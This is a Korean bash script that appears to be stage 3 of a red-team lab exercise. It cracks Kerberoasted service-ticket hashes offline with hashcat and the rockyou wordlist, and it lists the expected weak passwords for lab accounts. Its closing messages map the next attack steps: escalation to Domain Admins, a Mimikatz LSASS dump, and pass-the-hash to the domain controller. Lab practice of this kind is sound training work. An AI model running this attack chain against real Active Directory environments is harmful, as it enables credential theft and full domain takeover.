#!/bin/bash
# ============================================================
# 3단계 — TGS 오프라인 크랙 (A3-04) — hashcat
# ============================================================
# Kali에서 오프라인 실행 (네트워크 증거 없음, 시각만 기록)
# ============================================================

set -euo pipefail

TGS_FILE="${1:-/tmp/kerberoast-tgs.txt}"
WORDLIST="/usr/share/wordlists/rockyou.txt"

echo "=============================================="
echo " 3단계: TGS 오프라인 크랙 (hashcat)"
echo "=============================================="

if [ ! -f "$TGS_FILE" ]; then
  echo "[!] TGS 해시 파일 없음: $TGS_FILE"
  echo "    Invoke-Kerberoast로 먼저 TGS 해시를 추출하세요 (COMMANDS.md 참고)."
  exit 1
fi

# rockyou.txt 압축 해제 (최초 1회)
if [ ! -f "$WORDLIST" ]; then
  echo "[*] rockyou.txt 압축 해제..."
  sudo gunzip /usr/share/wordlists/rockyou.txt.gz 2>/dev/null || true
fi

echo ""
echo " 입력: $TGS_FILE"
echo " 사전: $WORDLIST"
echo " 모드: 13100 (Kerberos 5 TGS-REP etype 23 / RC4)"
echo ""

# 기대 결과:
#   EMP-011 (kim.jh2)  → Password1     (rockyou 상위)
#   svc_backup         → Qwerty123     (rockyou 상위)
#   svc_wms            → 크랙 불가     (25자 무작위)

hashcat -m 13100 "$TGS_FILE" "$WORDLIST" \
  --force \
  --potfile-disable \
  -o /tmp/cracked-tgs.txt

echo ""
echo "── 크랙 결과 ──"
cat /tmp/cracked-tgs.txt 2>/dev/null || echo "(결과 없음)"
echo ""
echo "── 다음 단계 ──"
echo " EMP-011 크랙 성공 → GG_ITOps → 로컬 Administrators (D-35)"
echo " svc_backup 크랙 성공 → Domain Admins 직행"
echo ""
echo " A3-05: EMP-011로 runas → Mimikatz LSASS 덤프"
echo " A3-06: PtH → SKY-DC01 접근"
echo ""
echo " 크랙 결과는 레포에 커밋하지 않는다. 실습 종료 시 삭제."
